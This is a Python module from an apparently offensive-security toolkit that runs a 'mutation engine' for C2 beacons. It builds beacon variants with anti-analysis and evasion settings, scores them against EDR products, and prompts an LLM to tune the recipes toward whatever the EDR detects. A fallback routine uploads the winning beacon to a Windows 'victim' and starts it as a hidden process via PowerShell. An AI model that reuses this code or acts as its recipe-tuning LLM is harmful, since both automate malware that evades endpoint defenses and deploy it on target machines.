"""Mutation engine orchestration, promotion and Windows fallback entrypoint."""

from __future__ import annotations

import json
import re
import secrets
import time
from collections.abc import Callable
from dataclasses import dataclass, field, replace
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from modules.beacon_mutation.longevity import observation_id, sensor_signature, series_id
from modules.beacon_mutation.matrix import (
    SURFACE_UNKNOWN,
    collect_matrix_rows,
    matrix_row_from_record,
    normalize_surface,
)
from modules.beacon_mutation.oracle import LabOracle, OracleDecision
from modules.beacon_mutation.priors import best_recipes_hint, prompt_hint, recipe_knobs
from modules.beacon_mutation.recipes import (
    LINUX_TARGET,
    SCHEMA_ID,
    BeaconMutationRecipe,
    RecipeStore,
    RecipeValidationError,
    load_recipe,
    render_recipe,
    validate_recipe,
)
from modules.beacon_mutation.sandbox import CandidateArtifacts, SandboxBuilder
from modules.beacon_mutation.surfaces import recipe_affects_surface, recipe_change_surfaces

FALLBACK_FLAG = "loop_windows_mutation_fallback"
MAX_CANDIDATES = 6
MAX_SECONDS = 3600.0
DEFAULT_GOAL = "situational awareness and safe data discovery"


@dataclass
class MutationReport:
    """Summary of one mutation run."""

    run_id: str
    accepted: bool = False
    profile_id: str = ""
    recipe: BeaconMutationRecipe | None = None
    reason: str = ""
    candidates: list[dict[str, Any]] = field(default_factory=list)
    candidates_dir: list[str] = field(default_factory=list)
    started_at: str = ""
    finished_at: str = ""
    elapsed_s: float = 0.0
    best_artifact: CandidateArtifacts | None = None
    detection_surface: str = SURFACE_UNKNOWN

    def to_mapping(self) -> dict[str, Any]:
        """Serialize the report without leaking binary content."""
        return {
            "run_id": self.run_id,
            "accepted": self.accepted,
            "profile_id": self.profile_id,
            "recipe": self.recipe.to_mapping() if self.recipe else None,
            "reason": self.reason,
            "candidates": list(self.candidates),
            "matrix": self.matrix_rows(),
            "started_at": self.started_at,
            "finished_at": self.finished_at,
            "elapsed_s": round(self.elapsed_s, 3),
            "detection_surface": self.detection_surface,
        }

    def matrix_rows(self) -> list[dict[str, Any]]:
        """Return normalized matrix rows for all candidates in this run."""
        rows: list[dict[str, Any]] = []
        for candidate in self.candidates:
            if not isinstance(candidate, dict):
                continue
            row = matrix_row_from_record(candidate, self.run_id)
            if row is not None:
                rows.append(row)
        return rows


def _default_recipes() -> list[BeaconMutationRecipe]:
    return [
        validate_recipe(
            {
                "schema": SCHEMA_ID,
                "id": "windows_lab_baseline",
                "description": "Lab build with VM checks skipped and per-build randomized nonce/key/jitter.",
                "params": {
                    "anti_analysis": {
                        "skip_debugger": 1,
                        "skip_bios": 1,
                        "skip_uptime": 1,
                        "skip_ram": 1,
                        "allow_vm_build": True,
                        "lab_insecure_tls": True,
                    }
                },
                "randomize": True,
            }
        )
    ]


class MutationEngine:
    """Search recipes, build sandbox candidates, evaluate and promote winners."""

    def __init__(
        self,
        *,
        store: RecipeStore | None = None,
        builder: SandboxBuilder | None = None,
        oracle_factory: Callable[..., LabOracle] | None = None,
        llm_complete: Callable[[str, int], str] | None = None,
        max_candidates: int | None = None,
        max_seconds: float | None = None,
        llm_retries: int = 1,
        log: Callable[[str], None] = print,
    ) -> None:
        self.store = store or RecipeStore()
        self.builder = builder or SandboxBuilder(store=self.store)
        self.oracle_factory = oracle_factory
        self.llm_complete = llm_complete
        self.max_candidates = int(max_candidates or MAX_CANDIDATES)
        self.max_seconds = float(max_seconds or MAX_SECONDS)
        self.llm_retries = min(3, max(0, int(llm_retries)))
        self.log = log
        self._prior_rows_cache: list[dict[str, Any]] | None = None

    def _prior_rows(self) -> list[dict[str, Any]]:
        """Return stored matrix rows once per run for prior hints."""
        if self._prior_rows_cache is None:
            try:
                self._prior_rows_cache = list(collect_matrix_rows(self.store.reports_dir))
            except Exception:
                self._prior_rows_cache = []
        return list(self._prior_rows_cache)

    def _detection_surface(self, edr_name: str, payload: dict[str, Any]) -> str:
        """Resolve the configured EDR detection surface when declared."""
        explicit = payload.get("_edr_surface") or payload.get("mutation_detection_surface")
        if explicit:
            return normalize_surface(explicit)
        if not edr_name:
            return SURFACE_UNKNOWN
        try:
            from modules import edr_catalog

            profile = edr_catalog.get(edr_name)
            if profile is None:
                return SURFACE_UNKNOWN
            meta = getattr(profile, "matrix", {}) or {}
            if not isinstance(meta, dict):
                return SURFACE_UNKNOWN
            return normalize_surface(meta.get("detection_surface"))
        except Exception:
            return SURFACE_UNKNOWN

    def _recipes(self, preferred: str, platform_hint: str = "") -> list[BeaconMutationRecipe]:
        wanted = str(preferred or "").strip().lower()
        seeds = self.store.list_seeds()
        profiles = self.store.list_profiles()
        pool = seeds + profiles or _default_recipes()
        if wanted:
            found = [recipe for recipe in pool if recipe.id == wanted]
            if found:
                return found[:1]
            path = Path(wanted)
            if path.is_file():
                return [load_recipe(path)]
            raise RecipeValidationError(f"recipe not found: {preferred}")
        hint = str(platform_hint or "").strip().lower()
        if hint == "linux":
            linux_pool = [recipe for recipe in pool if recipe.target == LINUX_TARGET]
            if linux_pool:
                return linux_pool
        elif hint in ("", "windows"):
            windows_pool = [recipe for recipe in pool if recipe.target != LINUX_TARGET]
            if windows_pool:
                return windows_pool
        return pool or _default_recipes()

    def _platform_hint(self, payload: dict[str, Any], edr_name: str, explicit: str = "") -> str:
        hint = str(explicit or payload.get("_edr_platform", "") or "").strip().lower()
        if hint:
            return hint
        if edr_name:
            try:
                from modules import edr_catalog

                profile = edr_catalog.get(edr_name)
                if profile is not None:
                    return str(profile.platform or "").strip().lower()
            except Exception:
                pass
        return ""

    def run(
        self,
        *,
        target: str,
        payload: dict[str, Any],
        sessions_dir: Path,
        edr_name: str = "",
        recipe_id: str = "",
        budget: dict[str, int] | None = None,
        baseline: dict[str, Any] | None = None,
        target_platform: str = "",
    ) -> MutationReport:
        """Run a bounded mutation search and promote the first accepted recipe."""
        run_id = f"mut_{datetime.now(UTC).strftime('%Y%m%d_%H%M%S')}_{secrets.token_hex(3)}"
        self._prior_rows_cache = None
        started = time.monotonic()
        report = MutationReport(
            run_id=run_id,
            started_at=datetime.now(UTC).isoformat(),
        )
        surface = self._detection_surface(edr_name, payload)
        report.detection_surface = surface
        if surface != SURFACE_UNKNOWN:
            self.log(f"[mutation] detection surface={surface}")
        max_candidates = min(
            self.max_candidates,
            int((budget or {}).get("max_candidates", self.max_candidates) or self.max_candidates),
        )
        max_seconds = min(
            self.max_seconds, float((budget or {}).get("max_seconds", self.max_seconds) or self.max_seconds)
        )
        platform_hint = self._platform_hint(payload, edr_name, target_platform)
        try:
            queue = list(self._recipes(recipe_id, platform_hint))
        except Exception as exc:
            report.reason = str(exc)[:200]
            report.finished_at = datetime.now(UTC).isoformat()
            return report
        if not queue:
            queue = _default_recipes()
        if queue:
            platform_hint = "linux" if queue[0].target == LINUX_TARGET else "windows"
        try:
            from modules import edr_targets

            resolver_payload = dict(payload)
            if platform_hint:
                resolver_payload["_edr_platform"] = platform_hint
            machine, _machine_error = edr_targets.resolve_machine(target, resolver_payload)
            build_payload_base = edr_targets.prepare_payload_for_machine(machine, resolver_payload)
            if platform_hint:
                build_payload_base["_edr_platform"] = platform_hint
            if build_payload_base.get("c2_bind_address") != payload.get("c2_bind_address"):
                self.log(
                    f"[mutation] C2 relay: {payload.get('c2_bind_address')} -> "
                    f"{build_payload_base.get('c2_bind_address')} for {machine.name if machine else target}"
                )
        except Exception:
            build_payload_base = dict(payload)
        seen: set[str] = set()
        parent_by_recipe: dict[str, str] = {}
        index = 0
        while queue and index < max_candidates:
            if time.monotonic() - started >= max_seconds:
                report.reason = "mutation budget exhausted (time)"
                break
            recipe = queue.pop(0)
            cache_key = recipe.digest()
            if cache_key in seen:
                continue
            seen.add(cache_key)
            index += 1
            candidate_id = f"cand_{index:02d}"
            candidate_payload = dict(build_payload_base)
            candidate_payload["beacon_client_id"] = f"lzmut_{run_id[-6:]}_{index:02d}"
            fingerprint = recipe.digest()
            obs_id = observation_id(run_id, candidate_id, index, fingerprint)
            row: dict[str, Any] = {
                "candidate_id": candidate_id,
                "attempt_index": index,
                "recipe_id": recipe.id,
                "recipe_fingerprint": fingerprint,
                "observation_id": obs_id,
                "parent_observation_id": parent_by_recipe.get(fingerprint, ""),
                "change_surfaces": sorted(recipe_change_surfaces(recipe)),
                "knobs": recipe_knobs(recipe),
            }
            try:
                candidate = self.builder.prepare(
                    recipe,
                    candidate_payload,
                    Path(sessions_dir),
                    run_id,
                    candidate_id,
                )
                row.update(
                    {
                        "seed": candidate.seed,
                        "nonce": candidate.nonce,
                        "client_id": candidate.client_id,
                        "hashes": candidate.hashes(),
                        "build_metadata": dict(getattr(candidate, "build_metadata", {}) or {}),
                    }
                )
                oracle = self._oracle(target, sessions_dir, candidate_payload, edr_name)
                decision = oracle.evaluate(candidate, self.log, baseline=baseline)
            except Exception as exc:
                decision = OracleDecision(accepted=False, reasons=(f"{type(exc).__name__}: {str(exc)[:180]}",))
                candidate = None
            row["decision"] = decision.to_mapping()
            matrix_view = dict((row.get("decision") or {}).get("matrix") or {})
            row["sensor_signature"] = matrix_view.get("sensor_signature") or sensor_signature(matrix_view)
            row["series_id"] = series_id(fingerprint, row["sensor_signature"])
            report.candidates.append(row)
            self.store.append_report(run_id, row)
            self.log(
                f"[mutation] {candidate_id} recipe={recipe.id} accepted={decision.accepted} reasons={decision.reasons}"
            )
            if decision.accepted and candidate is not None:
                self.store.save_profile(recipe)
                report.accepted = True
                report.profile_id = recipe.id
                report.recipe = recipe
                report.best_artifact = candidate
                report.reason = "candidate passed static, positive-control, fail-closed EDR and beacon-loop gates"
                break
            if self.llm_complete is not None and index < max_candidates:
                proposal = self._llm_proposal(recipe, decision, index + 1, surface=surface)
                if proposal is not None and proposal.digest() not in seen:
                    parent_by_recipe.setdefault(proposal.digest(), obs_id)
                    queue.append(proposal)
        report.finished_at = datetime.now(UTC).isoformat()
        report.elapsed_s = time.monotonic() - started
        if not report.accepted and not report.reason:
            report.reason = "no candidate passed the acceptance gates"
        return report

    def _oracle(self, target: str, sessions_dir: Path, payload: dict[str, Any], edr_name: str) -> LabOracle:
        if self.oracle_factory is not None:
            return self.oracle_factory(
                target=target,
                sessions_dir=sessions_dir,
                payload=payload,
                edr_name=edr_name,
            )
        return LabOracle(target=target, sessions_dir=Path(sessions_dir), payload=payload, edr_name=edr_name)

    def _llm_proposal(
        self,
        previous: BeaconMutationRecipe,
        decision: OracleDecision,
        index: int,
        *,
        surface: str = SURFACE_UNKNOWN,
    ) -> BeaconMutationRecipe | None:
        if self.llm_complete is None:
            return None
        if previous.target == LINUX_TARGET:
            target_name = "BlackSandBeacon/BlackWraith Linux"
            allowed = (
                "target, sleep_base_ms, min_jitter_pct, max_jitter_pct, user_agent, user_agent_1..3, "
                "binary_name, masq, compile_on_victim, self_delete, anti_debug, wipe_env, seal_state, "
                "client_id_suffix"
            )
            prefix = "blacksandbeacon_llm_candidate_"
        else:
            target_name = "Windows beacon"
            allowed = (
                "anti_analysis, sleep_base_ms, min_jitter_pct, max_jitter_pct, sleep_obfuscation, "
                "malleable_route, user_agent, user_agent_1..3, xor_key_hex, output_name"
            )
            prefix = "windows_llm_candidate_"
        surface_hint = (
            f"Measured detection surface is {surface}; only choose knobs that can change that surface.\n"
            if surface != SURFACE_UNKNOWN
            else ""
        )
        prior_hint = ""
        try:
            prior_rows = self._prior_rows()
            decision_matrix = dict(getattr(decision, "matrix", {}) or {})
            sensor = sensor_signature(decision_matrix)
            prior_hint = prompt_hint(prior_rows, sensor=sensor) if sensor else ""
            field_hint = best_recipes_hint(prior_rows, sensor=decision_matrix, min_cluster_observations=3)
            if field_hint:
                prior_hint = f"{prior_hint}\n{field_hint}".strip()
        except Exception:
            prior_hint = ""
        prior_block = f"{prior_hint}\n" if prior_hint else ""
        last_error = ""
        for attempt in range(1, self.llm_retries + 2):
            corrective = f"Previous attempt was rejected: {last_error}\n" if last_error else ""
            prompt = (
                f"You are improving a {target_name} build recipe inside a sanctioned lab.\n"
                "Return ONLY one YAML document with schema lazyown.beacon-mutation/v1.\n"
                f"Keep target={previous.target}. Allowed params: {allowed}.\n"
                "Patches require path, sha256 of the base file and a valid unified diff.\n"
                "Constraints: binary_name matches [A-Za-z0-9_.-]{1,64}; client_id_suffix matches "
                "[A-Za-z0-9_]{1,32}; masq is non-empty; boolean flags use true/false; sleep_base_ms, "
                "min_jitter_pct and max_jitter_pct are integers.\n"
                f"{surface_hint}"
                f"{prior_block}"
                f"{corrective}"
                f"Previous recipe:\n{json.dumps(previous.to_mapping(), sort_keys=True)[:6000]}\n"
                f"Oracle result:\n{json.dumps(decision.to_mapping(), sort_keys=True)[:3000]}\n"
                "Keep changes minimal, valid and reproducible. Use id "
                f"{prefix}{index}.\n"
            )
            self.log(
                f"[mutation] llm proposal requested attempt={index} try={attempt} "
                f"target={previous.target} surface={surface}"
            )
            try:
                reply = str(self.llm_complete(prompt, 1200) or "")
            except Exception as exc:
                last_error = f"call failed: {str(exc)[:140]}"
                self.log(f"[mutation] llm proposal call failed: {last_error}")
                continue
            text = reply.strip()
            if not text:
                last_error = "empty reply"
                self.log("[mutation] llm proposal returned empty reply")
                continue
            if text.startswith("```"):
                text = re.sub(r"^```(?:yaml|yml)?\s*|\s*```$", "", text, flags=re.S).strip()
            try:
                import yaml

                data = yaml.safe_load(text)
                recipe = validate_recipe(data)
            except Exception as exc:
                last_error = f"{type(exc).__name__}: {str(exc)[:140]}"
                self.log(f"[mutation] llm proposal rejected: {last_error}")
                continue
            if recipe.target != previous.target:
                last_error = f"target changed from {previous.target} to {recipe.target}"
                self.log(f"[mutation] llm proposal rejected: {last_error}")
                continue
            if not recipe_affects_surface(recipe, surface):
                last_error = f"recipe {recipe.id} does not change declared surface {surface}"
                self.log(f"[mutation] llm proposal skipped: {last_error}")
                continue
            self.log(f"[mutation] llm proposal accepted recipe={recipe.id} target={recipe.target}")
            return recipe
        return None


def fallback_enabled(payload: dict[str, Any] | None = None) -> bool:
    """Return whether the last-resort mutation fallback is armed."""
    data = payload or {}
    value = data.get(FALLBACK_FLAG)
    if isinstance(value, bool):
        return value
    return str(value or "").strip().lower() in ("1", "true", "yes", "on")


def _deploy_artifact_to_guest(
    candidate: CandidateArtifacts,
    payload: dict[str, Any],
    recipe: BeaconMutationRecipe | None,
    log: Callable[[str], None],
    machine: Any = None,
) -> bool:
    from modules import edr_targets

    if machine is None:
        machine, _machine_error = edr_targets.resolve_machine(str(payload.get("rhost", "") or ""), payload)
    if machine is None:
        log("[mutation] guest deploy failed: target machine could not be resolved")
        return False
    safe_id = re.sub(r"[^A-Za-z0-9_]", "_", candidate.client_id)[:48] or "lazyown_mutant"
    guest_path = f"C:\\Windows\\Temp\\{safe_id}.exe"
    upload_ok, upload_out = edr_targets.guest_upload(machine, candidate.beacon_path, guest_path, payload)
    if not upload_ok:
        log(f"[mutation] guest upload failed: {str(upload_out)[-200:]}")
        return False
    env = dict(render_recipe(recipe, seed=candidate.seed).env) if recipe is not None else {}
    anti = dict(payload.get("anti_analysis") or {})
    flags = []
    for env_key, field_name in (
        ("AA_SKIP_DEBUGGER", "skip_debugger"),
        ("AA_SKIP_BIOS", "skip_bios"),
        ("AA_SKIP_UPTIME", "skip_uptime"),
        ("AA_SKIP_RAM", "skip_ram"),
    ):
        value = env.get(env_key)
        if value is None:
            value = 1 if anti.get(field_name) else 0
        flags.append(f"$env:{env_key}='{value}';")
    script = f"{' '.join(flags)} Start-Process -FilePath '{guest_path}' -WindowStyle Hidden"
    launched, launch_out = edr_targets.guest_exec_powershell(machine, script, 120, payload)
    if not launched:
        log(f"[mutation] guest launch failed: {str(launch_out)[-200:]}")
        return False
    log(f"[mutation] mutated beacon launched on guest: {guest_path} (client={candidate.client_id})")
    return True


def _show_recipe(
    recipe: BeaconMutationRecipe,
    code_log: Callable[[str, str, str], None] | None,
    tlog: Callable[[str], None],
) -> None:
    """Render one mutation recipe as highlighted YAML.

    Args:
        recipe: Recipe about to be built or deployed.
        code_log: Optional ``(language, code, title)`` display callback.
        tlog: Plain log callback used when no display callback is wired.
    """
    if code_log is None:
        tlog(f"[handoff] mutation recipe {recipe.id}")
        return
    try:
        import yaml

        text = yaml.safe_dump(recipe.to_mapping(), sort_keys=False, allow_unicode=True)
    except Exception:
        text = json.dumps(recipe.to_mapping(), indent=2, default=str)
    try:
        code_log("yaml", text, f"mutation recipe {recipe.id}")
    except Exception:
        tlog(f"[handoff] mutation recipe {recipe.id}")


def run_windows_mutation_fallback(
    payload: dict[str, Any],
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
    client_id: str = "",
    *,
    store: RecipeStore | None = None,
    builder: SandboxBuilder | None = None,
    llm_complete: Callable[[str, int], str] | None = None,
    code_log: Callable[[str, str, str], None] | None = None,
    recipe_id: str = "",
) -> bool:
    """Last-resort Windows fallback: promote/build/deploy a mutated beacon.

    Args:
        payload: Live payload mapping.
        tlog: Log callback.
        sessions_dir: Live sessions directory.
        target: Victim address.
        client_id: Expected handoff client id; when omitted a fresh id is used.
        store: Optional recipe store override (tests).
        builder: Optional sandbox builder override (tests).
        llm_complete: Optional LLM callback for recipe mutation proposals.
        code_log: Optional ``(language, code, title)`` callback that
            renders the recipe with syntax highlighting.
        recipe_id: Optional preferred recipe selected from field-gated lab
            priors.

    Returns:
        True when a candidate was accepted (or an existing profile deployed).
    """
    if not fallback_enabled(payload):
        return False
    store = store or RecipeStore()
    builder = builder or SandboxBuilder(store=store)
    expected_id = str(client_id or payload.get("beacon_client_id", "") or "lazyown_auto").strip()
    try:
        profile = store.latest_profile()
        from modules import edr_targets

        machine, _machine_error = edr_targets.resolve_machine(target, payload)
        base_payload = edr_targets.prepare_payload_for_machine(machine, payload)
        if profile is not None and profile.target == LINUX_TARGET:
            profile = next(
                (candidate for candidate in reversed(store.list_profiles()) if candidate.target != LINUX_TARGET),
                None,
            )
        if profile is not None:
            tlog(f"[handoff] mutation fallback: deploying promoted profile {profile.id}")
            _show_recipe(profile, code_log, tlog)
            deploy_payload = dict(base_payload)
            deploy_payload["beacon_client_id"] = expected_id
            deploy_recipe = replace(profile, params={**profile.params, "client_id_suffix": ""})
            candidate = builder.prepare(
                deploy_recipe,
                deploy_payload,
                sessions_dir,
                f"fallback_{datetime.now(UTC).strftime('%Y%m%d_%H%M%S')}",
                "profile",
            )
            return _deploy_artifact_to_guest(candidate, deploy_payload, profile, tlog, machine)
        engine = MutationEngine(
            store=store,
            builder=builder,
            llm_complete=llm_complete,
            log=tlog,
        )
        report = engine.run(
            target=target,
            payload=payload,
            sessions_dir=sessions_dir,
            recipe_id=str(recipe_id or ""),
            target_platform="windows",
        )
        if not report.accepted or report.recipe is None or report.best_artifact is None:
            tlog(f"[handoff] mutation fallback found no viable beacon: {report.reason}")
            return False
        _show_recipe(report.recipe, code_log, tlog)
        deploy_payload = dict(base_payload)
        deploy_payload["beacon_client_id"] = expected_id
        deploy_recipe = replace(report.recipe, params={**report.recipe.params, "client_id_suffix": ""})
        candidate = builder.prepare(
            deploy_recipe,
            deploy_payload,
            sessions_dir,
            f"deploy_{report.run_id[-8:]}",
            "winner",
            seed=report.best_artifact.seed,
        )
        return _deploy_artifact_to_guest(candidate, deploy_payload, report.recipe, tlog, machine)
    except Exception as exc:
        tlog(f"[handoff] mutation fallback error: {str(exc)[:200]}")
        return False


__all__ = [
    "FALLBACK_FLAG",
    "MutationEngine",
    "MutationReport",
    "fallback_enabled",
    "run_windows_mutation_fallback",
]
